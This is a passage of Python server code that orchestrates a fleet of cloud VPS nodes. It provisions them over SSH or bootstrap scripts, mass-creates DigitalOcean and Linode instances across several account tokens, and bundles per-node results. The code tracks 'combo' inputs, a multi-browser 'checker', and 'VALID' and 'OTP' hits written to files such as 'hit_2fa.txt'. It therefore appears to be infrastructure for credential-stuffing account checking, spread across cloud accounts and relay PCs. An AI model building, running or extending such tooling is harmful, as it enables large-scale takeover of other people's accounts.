        vid = _validate_safe_id(vps_id, "vps_id")
        st = prov_jobs.get(vid)
        if st is None:
            return {"vps_id": vid, "status": "idle", "lines": []}
        return {"vps_id": vid, "status": st["status"], "lines": list(st["lines"])}

    async def _prepare_restore_bundle(
        vid: str,
        start_payload: dict | None,
        owner_user: str = "lilvoda",
        *,
        active_only: bool = False,
    ) -> bool:
        rlock = restore_locks.setdefault(vid, asyncio.Lock())
        async with rlock:
            last_jid = str((start_payload or {}).get("job_id") or "").strip()
            if last_jid and (not _VPS_ID_PAT.match(last_jid) or ".." in last_jid):
                last_jid = ""
            matched_job: dict | None = None
            if not last_jid and not active_only:
                for j in await db.list_jobs(limit=50, owner_user=owner_user):
                    if vid in (j.get("vps_ids") or []):
                        cand = str(j.get("job_id") or "").strip()
                        if cand and _VPS_ID_PAT.match(cand) and ".." not in cand:
                            last_jid = cand
                            matched_job = j
                            break
            if active_only and not last_jid:
                return False
            if last_jid and matched_job is None and not (start_payload or {}).get("output_name"):
                matched_job = await db.get_job(last_jid)
            raw_hint = str((start_payload or {}).get("output_name") or "").strip()
            if not raw_hint and matched_job is not None:
                jcfg = matched_job.get("config") or {}
                raw_hint = str((jcfg.get("per_vps_filenames") or {}).get(vid) or jcfg.get("output_name_override") or jcfg.get("filename") or "").strip()
            folder_hint = _canon_folder_name(raw_hint, {}) if raw_hint else ""
            if not folder_hint or not _VPS_ID_PAT.match(folder_hint) or ".." in folder_hint:
                folder_hint = last_jid

            valid_lines: list[str] = []
            otp_lines: list[str] = []
            if last_jid:
                valid_rows = await db.export_hits(last_jid, hit_type="VALID", dedup="none", owner_user=owner_user)
                valid_lines = [str(r.get("raw_line") or "").strip() for r in valid_rows if r.get("vps_id") == vid and str(r.get("raw_line") or "").strip()]
                otp_rows = await db.export_hits(last_jid, hit_type="OTP", dedup="none", owner_user=owner_user)
                otp_lines = [str(r.get("raw_line") or "").strip() for r in otp_rows if r.get("vps_id") == vid and str(r.get("raw_line") or "").strip()]

            if await db.get_node_owner(vid) is None:
                return False

            def _build_zip_sync(job_zip_bytes: bytes | None) -> bool:
                merged: dict[str, str] = {}
                rdir = _tenant_subdir(owner_user, "restore_bundles")
                dst = os.path.join(rdir, f"{vid}.zip")
                prefix = f"{folder_hint}/" if (active_only and folder_hint) else ""
                if os.path.isfile(dst):
                    with contextlib.suppress(Exception):
                        with open(dst, "rb") as fh:
                            ex_rb = _validate_and_read_output_zip(fh.read(), entry_checker=_is_allowed_archive_entry)
                        if prefix:
                            ex_rb = {k: v for k, v in ex_rb.items() if k.startswith(prefix)}
                        merged = _merge_output_maps(merged, ex_rb)
                vps_zip = os.path.join(_tenant_subdir(owner_user, "vps_outputs"), f"{vid}.zip")
                if os.path.isfile(vps_zip):
                    with contextlib.suppress(Exception):
                        with open(vps_zip, "rb") as fh:
                            vp = _validate_and_read_output_zip(fh.read(), entry_checker=_is_allowed_archive_entry)
                        if prefix:
                            vp = {k: v for k, v in vp.items() if k.startswith(prefix)}
                        merged = _merge_output_maps(merged, vp)
                if job_zip_bytes and folder_hint:
                    with contextlib.suppress(Exception):
                        jp = _validate_and_read_output_zip(job_zip_bytes, entry_checker=_is_allowed_output_entry)
                        remapped = {f"{folder_hint}/{rel}": txt for rel, txt in jp.items()}
                        merged = _merge_output_maps(merged, remapped)
                if folder_hint and valid_lines:
                    dk = f"{folder_hint}/.done_valid.txt"
                    ex = [ln.strip() for ln in merged.get(dk, "").splitlines() if ln.strip()]
                    seen = {ln.split("|", 1)[0].strip().lower() for ln in ex}
                    add: list[str] = []
                    for ln in valid_lines:
                        kl = ln.split("|", 1)[0].strip().lower()
                        if kl and kl not in seen:
                            seen.add(kl)
                            add.append(ln)
                    if ex or add:
                        merged[dk] = "\n".join(ex + add) + "\n"
                if folder_hint and otp_lines:
                    ok_fn = f"{folder_hint}/hit_2fa.txt"
                    ex_o = [ln.strip() for ln in merged.get(ok_fn, "").splitlines() if ln.strip()]
                    seen_o = set(ex_o)
                    add_o = [ln for ln in otp_lines if ln not in seen_o and not seen_o.add(ln)]
                    if ex_o or add_o:
                        merged[ok_fn] = "\n".join(ex_o + add_o) + "\n"
                if not merged:
                    return False
                os.makedirs(rdir, exist_ok=True)
                tmp = f"{dst}.tmp.{secrets.token_hex(4)}"
                try:
                    with zipfile.ZipFile(tmp, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                        for arc_k in sorted(merged.keys()):
                            zf.writestr(arc_k, merged[arc_k].encode("utf-8"))
                    os.replace(tmp, dst)
                finally:
                    with contextlib.suppress(OSError):
                        if os.path.exists(tmp):
                            os.remove(tmp)
                return True

            job_zip_bytes: bytes | None = None
            if last_jid and folder_hint:
                job_zip = os.path.join(_tenant_subdir(owner_user, "jobs"), last_jid, "outputs", f"{vid}.zip")
                async with _get_job_lock(last_jid):
                    if os.path.isfile(job_zip):
                        with contextlib.suppress(OSError):
                            with open(job_zip, "rb") as jfh:
                                job_zip_bytes = jfh.read()

            return await asyncio.to_thread(_build_zip_sync, job_zip_bytes)

    async def _backup_running_states_once() -> dict:
        nodes, _ = await _list_nodes_live()
        running = [
            n for n in nodes
            if str(n.get("effective_state") or "").upper() in ("RUNNING", "ROTATING", "STARTING")
        ]
        backed_up: list[str] = []
        for n in running:
            vid = str(n.get("vps_id") or "")
            if not vid:
                continue
            n_owner = str(n.get("owner_user") or resolved_user)
            last_start = await db.get_last_start_payload(vid) or {}
            tel_jid = str((n.get("telemetry") or {}).get("job_id") or n.get("job_id") or "").strip()
            if not tel_jid:
                continue
            start_hint = dict(last_start) if str(last_start.get("job_id") or "") == tel_jid else {"job_id": tel_jid}
            if not start_hint.get("output_name"):
                jrow = await db.get_job(tel_jid)
                jcfg = (jrow or {}).get("config") or {}
                pvf = (jcfg.get("per_vps_filenames") or {}).get(vid) or ""
                out_hint = str(pvf or jcfg.get("output_name_override") or jcfg.get("filename") or "").strip()
                cn = _canon_folder_name(out_hint, {}) if out_hint else ""
                start_hint["output_name"] = cn or tel_jid
            if await _prepare_restore_bundle(vid, start_hint, owner_user=n_owner, active_only=True):
                state_backup_ts[vid] = time.time()
                backed_up.append(vid)
        return {"backed_up": backed_up, "skipped": max(0, len(nodes) - len(running))}

    app.state.run_state_backup_once = _backup_running_states_once

    async def _launch_ssh_provision(
        vid: str,
        body: ProvisionBody | ReplaceVpsBody,
        request: Request,
        *,
        replace_state: bool = False,
        auto_resume: bool = True,
    ) -> dict:
        mode = getattr(body, "mode", "ssh")
        if mode != "bootstrap" and not body.host.strip():
            raise HTTPException(status_code=400, detail="Host/IP required for SSH provisioning")
        prev_snap = await db.snapshot_node(vid)
        if replace_state and prev_snap is None:
            raise HTTPException(status_code=404, detail=f"Unknown VPS: {vid}")
        raw_owner = (
            str((prev_snap or {}).get("owner_user") or resolved_user)
            if replace_state
            else ((getattr(body, "owner_user", "") or "").strip() or resolved_user)
        )
        target_owner, target_user_rec, target_max_vps = await _validate_target_owner_for_vps(raw_owner)
        if not replace_state:
            if prev_snap is not None and str(prev_snap.get("owner_user") or resolved_user) != target_owner:
                raise HTTPException(status_code=409, detail=f"VPS ID {vid!r} is already owned by another user")
            if prev_snap is None and target_max_vps is not None:
                cur_vps = await db.count_nodes(target_owner)
                if cur_vps >= target_max_vps:
                    raise HTTPException(status_code=403, detail=f"VPS quota exceeded ({cur_vps}/{target_max_vps})")
        if (prov_jobs.get(vid) or {}).get("status") == "running":
            raise HTTPException(status_code=409, detail=f"Provision/replace already running for {vid}")

        raw_token = secrets.token_urlsafe(32)
        gw_pub_url, gw_pub_tok = _resolve_gw_cfg(loopback=False)
        rw_gw_url = (body.ufasproxy_url or gw_pub_url).strip()
        induk_url = _resolve_client_induk_url(body.induk_url, request, rw_gw_url)
        is_vip_target = bool(target_owner != resolved_user and (not target_user_rec or str(target_user_rec.get("role") or "") != "owner"))
        if is_vip_target:
            eff_repo_url = (os.environ.get("UFASPROXY_CLIENT_REPO_URL") or "https://github.com/lilvoda/ufas-client.git").strip()
            eff_ptr_url = ""
            eff_gw_url = f"{induk_url}/api/v1/agent/vpn"
            eff_gw_tok = raw_token
        else:
            eff_repo_url = body.repo_url
            eff_ptr_url = (body.pointer_url or default_pointer_url).strip()
            if (body.ufasproxy_url or "").strip():
                eff_gw_url = body.ufasproxy_url.strip()
                eff_gw_tok = (body.ufasproxy_token or gw_pub_tok).strip()
            else:
                eff_gw_url = f"{induk_url}/api/v1/agent/vpn"
                eff_gw_tok = raw_token
        eff_name = body.name.strip() or ((prev_snap or {}).get("name") or "") or vid
        eff_max_vps = target_max_vps if prev_snap is None else None
        if mode == "bootstrap":
            try:
                script = render_bootstrap_script(
                    induk_url, vid, raw_token, eff_repo_url, eff_ptr_url, eff_gw_url, eff_gw_tok,
                    tg_token="", tg_chat_id="",
                )
                win_script = render_bootstrap_windows(
                    induk_url, vid, raw_token, eff_repo_url, eff_ptr_url, eff_gw_url, eff_gw_tok,
                )
            except ValueError as ve:
                raise HTTPException(status_code=400, detail=str(ve))
            try:
                await db.register_node(
                    vid, eff_name, 3, raw_token, owner_user=target_owner, max_vps=eff_max_vps
                )
            except ValueError as ve:
                msg = str(ve)
                raise HTTPException(status_code=(403 if "quota exceeded" in msg.lower() else 409), detail=msg) from ve
            old_ws = hub.agent_sockets.pop(vid, None)
            if old_ws is not None:
                with contextlib.suppress(Exception):
                    await asyncio.wait_for(old_ws.close(code=4001), timeout=1.5)
            _invalidate_token_cache(vid)
            live_nodes.pop(vid, None)
            await _broadcast_snapshot()
            return {
                "ok": True,
                "vps_id": vid,
                "agent_token": raw_token,
                "bootstrap_script": script,
                "bootstrap_windows": win_script,
            }

        if len(prov_jobs) >= 64:
            for k in list(prov_jobs.keys())[:32]:
                if prov_jobs[k]["status"] != "running":
                    prov_jobs.pop(k, None)
        pstate = {"status": "running", "lines": []}
        prov_jobs[vid] = pstate

        async def _run_ssh_task() -> None:
            pre_created = [False]
            succeeded = [False]
            err_status = ["error"]

            async def _emit(line: str) -> None:
                pstate["lines"].append(line)
                if len(pstate["lines"]) > 250:
                    del pstate["lines"][:-250]
                await hub.broadcast_ui({"type": "provision_log", "vps_id": vid, "line": line}, owner_user=resolved_user, include_owner=True)

            async def _pre_register(os_tag: str, bench: dict) -> None:
                def_w = 4 if is_vip_target else int((bench or {}).get("recommended_workers") or 3)
                await db.register_node(
                    vid,
                    eff_name,
                    def_w,
                    raw_token,
                    os_info=os_tag,
                    benchmark=bench or None,
                    owner_user=target_owner,
                    max_vps=eff_max_vps,
                )
                if prev_snap is None:
                    pre_created[0] = True
                old_ws = hub.agent_sockets.pop(vid, None)
                if old_ws is not None:
                    with contextlib.suppress(Exception):
                        await asyncio.wait_for(old_ws.close(code=4001), timeout=1.5)
                _invalidate_token_cache(vid)
                live_nodes.pop(vid, None)

            eff_priv_key = body.private_key or ""
            eff_password = body.password or ""
            if not eff_priv_key.strip() and (getattr(body, "use_induk_ssh_key", False) or not eff_password):
                eff_priv_key, _ = _load_or_create_do_ssh_key()
                eff_password = ""

            try:
                await provision_via_ssh(
                    host=body.host.strip(),
                    port=body.port,
                    username=body.username.strip() or "root",
                    password=eff_password or None,
                    private_key=eff_priv_key or None,
                    vps_id=vid,
                    token=raw_token,
                    induk_url=induk_url,
                    repo_url=eff_repo_url,
                    pointer_url=eff_ptr_url,
                    ufasproxy_url=eff_gw_url,
                    ufasproxy_token=eff_gw_tok,
                    tg_token="",
                    tg_chat_id="",
                    on_log=_emit,
                    on_ready=_pre_register,
                    known_hosts_path=os.path.join(base_data, "known_hosts"),
                )
                if replace_state:
                    n_owner = str((prev_snap or {}).get("owner_user") or resolved_user)
                    last_start = await db.get_last_start_payload(vid)
                    await db.expire_unacked_commands(vid, reason="replaced")
                    if await _prepare_restore_bundle(vid, last_start, owner_user=n_owner):
                        ev_r = asyncio.Event()
                        rcmd = await _push_command_to_node(
                            vid,
                            "RESTORE_OUTPUTS",
                            {"restore_url": f"/api/v1/agent/restore-progress/{vid}", "full_restore": True},
                            ack_event=ev_r,
                        )
                        await _emit(f"[{vid}] Restoring saved output/progress state...")
                        rcid = str((rcmd or {}).get("cmd_id") or "")
                        if rcid and (ev_r.is_set() or vid in hub.agent_sockets):
                            try:
                                await asyncio.wait_for(ev_r.wait(), timeout=12.0)
                            except asyncio.TimeoutError:
                                pass
                        if rcid:
                            pending_cmd_acks.pop(rcid, None)
                    if auto_resume and last_start and last_start.get("job_id"):
                        jid_r = str(last_start["job_id"])
                        has_combo = bool(
                            last_start.get("local_combo_path")
                            or (_VPS_ID_PAT.match(jid_r) and ".." not in jid_r and os.path.isfile(os.path.join(_tenant_subdir(n_owner, "jobs"), jid_r, f"{vid}.txt")))
                        )
                        if has_combo:
                            resume_payload = dict(last_start)
                            if not is_vip_target:
                                resume_payload["args"], _, _, _ = _normalize_checker_sizing_args(
                                    last_start.get("args"),
                                    workers=int(auto_idle_cfg.get("default_workers") or 3),
                                    tabs=int(auto_idle_cfg.get("default_tabs") or 1),
                                    browsers=int(
                                        auto_idle_cfg.get("default_browsers")
                                        if auto_idle_cfg.get("default_browsers") is not None
                                        else 3
                                    ),
                                )
                            await _push_command_to_node(vid, "START", resume_payload)
                            await _emit(f"[{vid}] Auto-resuming job {jid_r}...")
                succeeded[0] = True
                await _broadcast_snapshot()
                await _emit(f"[{vid}] Ready")
                pstate["status"] = "ok"
            except UnsupportedOSError as oe:
                LOG.warning("Provision %s unsupported OS: %s", vid, oe)
                await _emit(f"[{vid}] ERROR: {oe}")
            except asyncio.CancelledError:
                err_status[0] = "error"
                raise
            except Exception as exc:
                LOG.warning("Provision %s failed: %s", vid, exc)
                await _emit(f"[{vid}] ERROR: {exc}")
            finally:
                if not succeeded[0]:
                    with contextlib.suppress(Exception):
                        _invalidate_token_cache(vid)
                        if prev_snap is not None:
                            await db.restore_node(prev_snap)
                        elif pre_created[0]:
                            await db.delete_node(vid)
                        await _broadcast_snapshot()
                    pstate["status"] = err_status[0]

        task = asyncio.create_task(_run_ssh_task())
        ssh_tasks.add(task)
        task.add_done_callback(ssh_tasks.discard)
        return {"ok": True, "vps_id": vid, "agent_token": raw_token, "status": "REPLACING" if replace_state else "PROVISIONING"}

    @app.post("/api/v1/vps/provision", dependencies=[Depends(require_owner_auth)])
    async def provision_vps(body: ProvisionBody, request: Request):
        vid = _validate_safe_id(body.vps_id, "vps_id")
        return await _launch_ssh_provision(
            vid, body, request, replace_state=bool(body.replace_state), auto_resume=bool(body.auto_resume)
        )

    @app.post("/api/v1/vps/{vps_id}/replace", dependencies=[Depends(require_owner_auth)])
    async def replace_vps(vps_id: str, body: ReplaceVpsBody, request: Request):
        vid = _validate_safe_id(vps_id, "vps_id")
        return await _launch_ssh_provision(
            vid, body, request, replace_state=True, auto_resume=bool(body.auto_resume)
        )

    @app.post("/api/v1/vip/vps/bootstrap", dependencies=[Depends(require_owner_auth)])
    async def vip_vps_bootstrap(body: VipBootstrapBody, request: Request):
        vid = _validate_safe_id(body.vps_id, "vps_id")
        target_owner, target_user_rec, target_max_vps = await _validate_target_owner_for_vps(body.owner_user)
        existing_owner = await db.get_node_owner(vid)
        if existing_owner is not None and existing_owner != target_owner:
            raise HTTPException(status_code=409, detail=f"VPS ID {vid!r} is already owned by another user")
        if existing_owner is None and target_max_vps is not None:
            cur_vps = await db.count_nodes(target_owner)
            if cur_vps >= target_max_vps:
                raise HTTPException(status_code=403, detail=f"VPS quota exceeded ({cur_vps}/{target_max_vps})")

        raw_token = secrets.token_urlsafe(32)
        gw_pub_url, _ = _resolve_gw_cfg(loopback=False)
        induk_url = _resolve_client_induk_url("", request, gw_pub_url)
        broker_url = f"{induk_url}/api/v1/agent/vpn"
        client_repo = (os.environ.get("UFASPROXY_CLIENT_REPO_URL") or "https://github.com/lilvoda/ufas-client.git").strip()
        try:
            script_unix = render_bootstrap_script(
                induk_url,
                vid,
                raw_token,
                repo_url=client_repo,
                pointer_url="",
                ufasproxy_url=broker_url,
                ufasproxy_token=raw_token,
                tg_token="",
                tg_chat_id="",
            )
            script_win = render_bootstrap_windows(
                induk_url,
                vid,
                raw_token,
                repo_url=client_repo,
                pointer_url="",
                ufasproxy_url=broker_url,
                ufasproxy_token=raw_token,
            )
        except ValueError as ve:
            raise HTTPException(status_code=400, detail=str(ve)) from ve

        eff_name = body.name.strip() or vid
        is_vip_boot = bool(target_owner != resolved_user and (not target_user_rec or str(target_user_rec.get("role") or "") != "owner"))
        eff_def_workers = 4 if is_vip_boot else body.default_workers
        try:
            await db.register_node(
                vid,
                eff_name,
                eff_def_workers,
                raw_token,
                owner_user=target_owner,
                max_vps=target_max_vps,
            )
        except ValueError as ve:
            msg = str(ve)
            raise HTTPException(status_code=(403 if "quota exceeded" in msg.lower() else 409), detail=msg) from ve
        old_ws = hub.agent_sockets.pop(vid, None)
        if old_ws is not None:
            with contextlib.suppress(Exception):
                await asyncio.wait_for(old_ws.close(code=4001), timeout=1.5)
        _invalidate_token_cache(vid)
        live_nodes.pop(vid, None)
        await _broadcast_snapshot()
        return {
            "ok": True,
            "vps_id": vid,
            "bootstrap_unix": script_unix,
            "bootstrap_win": script_win,
            "mode": "vip_self_service",
        }

    _DO_SLUG_RE = re.compile(r"^[a-z0-9](?:[a-z0-9-]{0,46}[a-z0-9])?\Z")
    _LINODE_IMAGE_RE = re.compile(r"^[a-z0-9][a-z0-9./-]{1,62}[a-z0-9]\Z")
    _CLOUD_API_BASES = {
        "digitalocean": "https://api.digitalocean.com/v2",
        "linode": "https://api.linode.com/v4",
    }

    def _cloud_err_msg(d_obj: dict | None, status_code: int) -> str:
        if isinstance(d_obj, dict):
            errs = d_obj.get("errors")
            if isinstance(errs, list) and errs:
                parts = [str(e.get("reason") or "").strip() for e in errs if isinstance(e, dict) and e.get("reason")]
                if parts:
                    return "; ".join(parts)
            if d_obj.get("message"):
                return str(d_obj["message"])
        return f"HTTP {status_code}"

    def _cloud_instance_info(provider: str, raw: dict | None) -> tuple[dict, str, str, bool]:
        if provider == "linode":
            info = raw if isinstance(raw, dict) and raw.get("id") is not None else {}
            status = str(info.get("status") or "").lower()
            ip = ""
            for cand in info.get("ipv4") or []:
                s_ip = str(cand or "").strip()
                if not s_ip:
                    continue
                try:
                    if not ipaddress.ip_address(s_ip).is_private:
                        ip = s_ip
                        break
                except ValueError:
                    continue
            return info, status, ip, (status == "running" and bool(ip))
        info = (raw or {}).get("droplet") if isinstance((raw or {}).get("droplet"), dict) else {}
        status = str(info.get("status") or "").lower()
        ip = ""
        for v4 in (info.get("networks") or {}).get("v4") or []:
            if isinstance(v4, dict) and v4.get("type") == "public" and v4.get("ip_address"):
                ip = str(v4["ip_address"])
                break
        return info, status, ip, (status == "active" and bool(ip))

    async def _resolve_do_relay_vid(requested: str = "auto") -> str:
        if getattr(app.state, "do_http_call", None) is not None:
            return ""
        req = (requested or "auto").strip()
        if req.lower() == "direct":
            return ""
        if req.lower() != "auto":
            if req not in hub.agent_sockets:
                raise HTTPException(status_code=503, detail=f"Relay node '{req}' is offline")
            return req
        nodes, _ = await _list_nodes_live()
        win_online = [
            n for n in nodes
            if str(n.get("vps_id") or "") in hub.agent_sockets
            and str(n.get("owner_user") or resolved_user) == resolved_user
            and "win" in f"{n.get('os_info') or ''} {(n.get('telemetry') or {}).get('os_info') or ''}".lower()
        ]
        if win_online:
            win_online.sort(key=lambda x: float(x.get("last_seen") or 0.0), reverse=True)
            return str(win_online[0]["vps_id"])
        raise HTTPException(
            status_code=503,
            detail="Tidak ada PC Windows online untuk relay — nyalakan agent di PC Windows atau pilih Direct (IP Induk)",
        )

    app.state.resolve_do_relay_vid = _resolve_do_relay_vid

    async def _do_api_call(
        token: str,
        method: str,
        path: str,
        payload: dict | None = None,
        *,
        relay_vid: str = "",
        provider: str = "digitalocean",
    ) -> tuple[int, dict]:
        custom_fn = getattr(app.state, "do_http_call", None)
        if custom_fn is not None:
            sig_p = inspect.signature(custom_fn).parameters
            if "provider" in sig_p or any(p.kind == inspect.Parameter.VAR_KEYWORD for p in sig_p.values()):
                return await custom_fn(token, method, path, payload, provider=provider)
            return await custom_fn(token, method, path, payload)

        if relay_vid:
            ws = hub.agent_sockets.get(relay_vid)
            if ws is None:
                return 503, {"message": f"Relay '{relay_vid}' disconnected"}
            req_id = secrets.token_hex(12)
            fut = asyncio.get_running_loop().create_future()
            pending_do_rpcs[req_id] = (relay_vid, fut)
            try:
                await ws.send_json({
                    "type": "do_rpc",
                    "req_id": req_id,
                    "upload_url": f"/api/v1/agent/do-rpc/{req_id}",
                    "provider": provider,
                    "method": method,
                    "path": path,
                    "token": token,
                    "payload": payload,
                })
                return await asyncio.wait_for(fut, timeout=35.0)
            except Exception as exc:
                return 502, {"message": f"Relay {relay_vid} error: {str(exc)[:180]}"}
            finally:
                pending_do_rpcs.pop(req_id, None)

        api_base = _CLOUD_API_BASES.get(provider, _CLOUD_API_BASES["digitalocean"])

        def _req_sync() -> tuple[int, dict]:
            data = json.dumps(payload).encode("utf-8") if payload is not None else None
            hdrs = {"Authorization": f"Bearer {token}", "Content-Type": "application/json"}
            req = urllib.request.Request(
                f"{api_base}{path}",
                data=data,
                headers=hdrs,
                method=method,
            )
            try:
                with urllib.request.urlopen(req, timeout=25.0) as resp:
                    raw = resp.read().decode("utf-8", "replace")
                    return int(getattr(resp, "status", 200)), (json.loads(raw) if raw else {})
            except urllib.error.HTTPError as he:
                raw = he.read().decode("utf-8", "replace")
                with contextlib.suppress(Exception):
                    he.close()
                try:
                    return int(he.code), json.loads(raw)
                except Exception:
                    return int(he.code), {"message": raw[:200]}
            except (urllib.error.URLError, TimeoutError, OSError, json.JSONDecodeError) as exc:
                return 502, {"message": str(exc)[:200]}

        return await asyncio.to_thread(_req_sync)

    @app.get("/api/v1/do/ssh-key", dependencies=[Depends(require_owner_auth)])
    async def get_do_ssh_key():
        _, pub_s = _load_or_create_do_ssh_key()
        return {"ok": True, "public_key": pub_s}

    def _parse_do_tokens(token: str = "", tokens: list[str] | None = None) -> list[str]:
        raw_items: list[str] = []
        if tokens:
            raw_items.extend(str(t) for t in tokens)
        if token:
            raw_items.extend(re.split(r"[\r\n,]+", str(token)))
        seen: set[str] = set()
        out: list[str] = []
        for item in raw_items:
            t = item.strip()
            if not t or t in seen:
                continue
            if len(t) < 10 or len(t) > 256 or any(ch.isspace() or ord(ch) < 32 for ch in t):
                raise HTTPException(status_code=400, detail="Invalid DigitalOcean token")
            seen.add(t)
            out.append(t)
        if not out or len(out) > 10:
            raise HTTPException(status_code=400, detail="Invalid DigitalOcean token")
        return out

    async def _do_check_quota(tok: str, *, relay_vid: str = "", provider: str = "digitalocean") -> dict:
        tok = (tok or "").strip()
        prov_label = "Linode" if provider == "linode" else "DigitalOcean"
        if not tok or any(ch.isspace() or ord(ch) < 32 for ch in tok):
            raise HTTPException(status_code=400, detail=f"Invalid {prov_label} token")
        st_acc, d_acc = await _do_api_call(tok, "GET", "/account", relay_vid=relay_vid, provider=provider)
        if st_acc in (401, 403):
            raise HTTPException(status_code=400, detail=f"Invalid or unauthorized {prov_label} token")
        if not (200 <= st_acc < 300):
            raise HTTPException(status_code=502, detail=f"{prov_label} account check failed ({st_acc})")
        tok_fp = hashlib.sha256(tok.encode("utf-8")).hexdigest()[:16]
        if provider == "linode":
            acc_email = str((d_acc or {}).get("email") or "")
            acc_status = "active"
            droplet_limit = 0
            name_field = "label"
        else:
            acc = (d_acc or {}).get("account") or {}
            acc_email = str(acc.get("email") or "")
            acc_status = str(acc.get("status") or "active").lower()
            droplet_limit = int(acc.get("droplet_limit") or 0)
            name_field = "name"
        if acc_status != "active":
            return {
                "account_email": acc_email,
                "account_status": acc_status,
                "droplet_limit": droplet_limit,
                "existing_count": 0,
                "reserved_in_flight": 0,
                "remaining": 0,
                "existing_names": set(),
                "tok_fp": tok_fp,
            }
        existing_drops: list[dict] = []
        for pg in range(1, 11):
            list_path = f"/linode/instances?page_size=500&page={pg}" if provider == "linode" else f"/droplets?per_page=200&page={pg}"
            st_dr, d_dr = await _do_api_call(tok, "GET", list_path, relay_vid=relay_vid, provider=provider)
            if not (200 <= st_dr < 300):
                raise HTTPException(status_code=502, detail=f"{prov_label} instance list failed ({st_dr})")
            if provider == "linode":
                batch_dr = [d for d in ((d_dr or {}).get("data") or []) if isinstance(d, dict)]
                existing_drops.extend(batch_dr)
                if pg >= int((d_dr or {}).get("pages") or 1) or not batch_dr:
                    break
            else:
                batch_dr = [d for d in ((d_dr or {}).get("droplets") or []) if isinstance(d, dict)]
                existing_drops.extend(batch_dr)
                next_pg = ((d_dr or {}).get("links") or {}).get("pages", {}).get("next")
                if not next_pg or len(batch_dr) < 200:
                    break
        existing_cnt = len(existing_drops)
        reserved_in_flight = 0
        for j in do_jobs.values():
            if j.get("status") != "running" or (j.get("provider") or "digitalocean") != provider:
                continue
            ptr = j.get("per_tok_req")
            if isinstance(ptr, dict):
                if tok_fp in ptr:
                    done_n = int((j.get("per_tok_done") or {}).get(tok_fp) or 0)
                    reserved_in_flight += max(0, int(ptr[tok_fp]) - done_n)
            elif j.get("tok_fp") == tok_fp:
                reserved_in_flight += max(0, int(j.get("requested_count") or 0) - len(j.get("droplets") or []))
        remaining = max(0, droplet_limit - existing_cnt - reserved_in_flight) if droplet_limit > 0 else None
        return {
            "account_email": acc_email,
            "account_status": acc_status,
            "droplet_limit": droplet_limit,
            "existing_count": existing_cnt,
            "reserved_in_flight": reserved_in_flight,
            "remaining": remaining,
            "existing_names": {str(d.get(name_field) or "").strip().lower() for d in existing_drops},
            "tok_fp": tok_fp,
        }

    @app.post("/api/v1/do/check", dependencies=[Depends(require_owner_auth)])
    async def do_check_quota(body: DoCheckBody):
        toks = _parse_do_tokens(body.token, body.tokens)
        relay_vid = await _resolve_do_relay_vid(body.relay_vps_id)
        qs = [await _do_check_quota(t, relay_vid=relay_vid, provider=body.provider) for t in toks]
        total_limit = sum(q["droplet_limit"] for q in qs if q.get("account_status", "active") == "active")
        total_exist = sum(q["existing_count"] for q in qs)
        total_res = sum(q["reserved_in_flight"] for q in qs)
        total_rem = sum(q["remaining"] for q in qs) if all(q["remaining"] is not None for q in qs) else None
        email_str = qs[0]["account_email"] if len(qs) == 1 else ", ".join(q["account_email"] or f"acct#{i + 1}" for i, q in enumerate(qs))
        return {
            "ok": True,
            "provider": body.provider,
            "relay_vps_id": relay_vid or "direct",
            "token_count": len(qs),
            "account_email": email_str,
            "droplet_limit": total_limit,
            "existing_count": total_exist,
            "reserved_in_flight": total_res,
            "remaining": total_rem,
            "accounts": [
                {
                    "email": q["account_email"],
                    "status": q.get("account_status", "active"),
                    "droplet_limit": q["droplet_limit"],
                    "existing_count": q["existing_count"],
                    "reserved_in_flight": q["reserved_in_flight"],
                    "remaining": q["remaining"],
                }
                for q in qs
            ],
        }

    @app.post("/api/v1/do/create", dependencies=[Depends(require_owner_auth)])
    async def do_create_droplets(body: DoCreateDropletsBody, request: Request):
        prov = body.provider
        prov_label = "Linode" if prov == "linode" else "DigitalOcean"
        toks = _parse_do_tokens(body.token, body.tokens)
        relay_vid = await _resolve_do_relay_vid(body.relay_vps_id)
        gw_pub_url, _ = _resolve_gw_cfg(loopback=False)
        base_induk_url = _resolve_client_induk_url("", request, gw_pub_url)
        region = (body.region or "").strip().lower()
        size = (body.size or "").strip().lower()
        image = (body.image or "").strip().lower()
        prefix = (body.name_prefix or "").strip().lower().strip("-")
        if prov == "linode":
            prefix = re.sub(r"-{2,}", "-", prefix)
        img_re = _LINODE_IMAGE_RE if prov == "linode" else _DO_SLUG_RE
        for lbl, val, pat in (("region", region, _DO_SLUG_RE), ("size", size, _DO_SLUG_RE), ("image", image, img_re), ("name_prefix", prefix, _DO_SLUG_RE)):
            if not pat.match(val):
                raise HTTPException(status_code=400, detail=f"Invalid {lbl}: {val!r}")

        async with do_create_lock:
            acct_list: list[dict] = []
            for t in toks:
                q = await _do_check_quota(t, relay_vid=relay_vid, provider=prov)
                acct_list.append({
                    "token": t,
                    "tok_fp": q["tok_fp"],
                    "email": q["account_email"] or "",
                    "status": q.get("account_status", "active"),
                    "droplet_limit": q["droplet_limit"],
                    "existing_count": q["existing_count"],
                    "reserved_in_flight": q["reserved_in_flight"],
                    "remaining": q["remaining"],
                    "cap": q["remaining"],
                    "existing_names": q["existing_names"],
                })
            droplet_limit = sum(a["droplet_limit"] for a in acct_list)
            existing_cnt = sum(a["existing_count"] for a in acct_list)
            reserved_in_flight = sum(a["reserved_in_flight"] for a in acct_list)
            all_bounded = all(a["remaining"] is not None for a in acct_list)
            total_rem = sum(a["remaining"] for a in acct_list) if all_bounded else None

            slots: list[dict] = []
            while len(slots) < body.count:
                added = False
                for a in acct_list:
                    if len(slots) >= body.count:
                        break
                    if a["status"] != "active":
                        continue
                    if a["cap"] is None or a["cap"] > 0:
                        if a["cap"] is not None:
                            a["cap"] -= 1
                        slots.append(a)
                        added = True
                if not added:
                    break
            if len(slots) < body.count:
                raise HTTPException(
                    status_code=409,
                    detail=f"Droplet quota exceeded ({existing_cnt} existing + {reserved_in_flight} pending + {body.count} requested > {droplet_limit} limit)",
                )

            if len(toks) > 1:
                by_fp: dict[str, list[dict]] = {}
                for s in slots:
                    by_fp.setdefault(s["tok_fp"], []).append(s)
                ordered: list[dict] = []
                prev_fp = ""
                while by_fp:
                    cands = [fp for fp in by_fp if fp != prev_fp] or list(by_fp)
                    random.shuffle(cands)
                    cands.sort(key=lambda fp: len(by_fp[fp]), reverse=True)
                    pick_fp = cands[0]
                    ordered.append(by_fp[pick_fp].pop())
                    if not by_fp[pick_fp]:
                        del by_fp[pick_fp]
                    prev_fp = pick_fp
                slots = ordered

            per_tok_req: dict[str, int] = {}
            for s in slots:
